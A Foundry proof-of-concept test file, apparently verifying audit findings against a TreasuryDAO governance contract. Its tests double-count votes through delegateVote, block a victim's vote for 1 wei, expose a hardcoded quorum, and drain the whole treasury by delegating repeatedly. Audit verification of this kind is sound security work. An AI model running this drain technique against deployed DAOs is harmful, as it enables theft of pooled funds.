// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {TreasuryDAO, IERC20} from "../src/TreasuryDAO.sol";

// Simple ERC20 mock with open minting, for testing only
contract MockToken is IERC20 {
    mapping(address => uint256) public balanceOf;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "insufficient");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "insufficient");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract TreasuryDAO_VerifyPoC is Test {
    TreasuryDAO dao;
    MockToken govToken;
    MockToken treasuryToken;

    address attacker = address(0xA11CE);
    address admin = address(0xAD41);
    address victim = address(0xB0B);
    address sink = address(0x5111);

    function setUp() public {
        govToken = new MockToken();
        treasuryToken = new MockToken();
        dao = new TreasuryDAO(address(govToken), admin);
        vm.warp(1 days); // propose() has a 1 hour cooldown from timestamp 0
    }

    function _propose(address target, bytes memory data) internal returns (uint256) {
        vm.prank(attacker);
        return dao.propose(target, 0, data, "poc");
    }

    function _forVotes(uint256 id) internal view returns (uint256 forVotes) {
        (,,,, forVotes,,,) = dao.getProposal(id);
    }

    // R-01: one balance is counted twice
    function test_R01_DoubleCountVoting() public {
        govToken.mint(attacker, 100 ether);
        uint256 id = _propose(address(0xdead), "");

        vm.prank(attacker);
        dao.vote(id, true);
        assertEq(_forVotes(id), 100 ether);

        vm.prank(attacker);
        dao.delegateVote(id, sink, true);
        assertEq(_forVotes(id), 200 ether);
    }

    // delegateVote can block another holder from voting, using 1 wei
    function test_R01_BlocksVictimVote() public {
        govToken.mint(attacker, 1);
        govToken.mint(victim, 1_000 ether);
        uint256 id = _propose(address(0xdead), "");

        vm.prank(attacker);
        dao.delegateVote(id, victim, true);

        vm.expectRevert("already voted");
        vm.prank(victim);
        dao.vote(id, false);
    }

    // R-02: quorum is based on a hardcoded value, not real supply
    function test_R02_QuorumNotBasedOnRealSupply() public {
        govToken.mint(attacker, 50_000 ether); // entire supply
        uint256 id = _propose(address(0xdead), "");

        vm.prank(attacker);
        dao.vote(id, true);

        vm.warp(block.timestamp + 3 days + 1);
        vm.expectRevert("quorum not met");
        dao.execute(id);
    }

    // C-01: repeated delegation reaches quorum, then the treasury is drained
    function test_C01_GovernanceDrain() public {
        treasuryToken.mint(address(dao), 10_000 ether);
        govToken.mint(attacker, 1_040 ether);

        bytes memory drain = abi.encodeWithSelector(IERC20.transfer.selector, attacker, 10_000 ether);
        uint256 id = _propose(address(treasuryToken), drain);

        vm.prank(attacker);
        dao.vote(id, true);

        // 193 x 1,040 = 200,720, above the 200,000 quorum
        for (uint160 i = 1; i <= 192; i++) {
            vm.prank(attacker);
            dao.delegateVote(id, address(0x10000 + i), true);
        }

        vm.warp(block.timestamp + 3 days + 1);
        dao.execute(id);

        assertEq(treasuryToken.balanceOf(attacker), 10_000 ether);
        assertEq(treasuryToken.balanceOf(address(dao)), 0);
    }
}
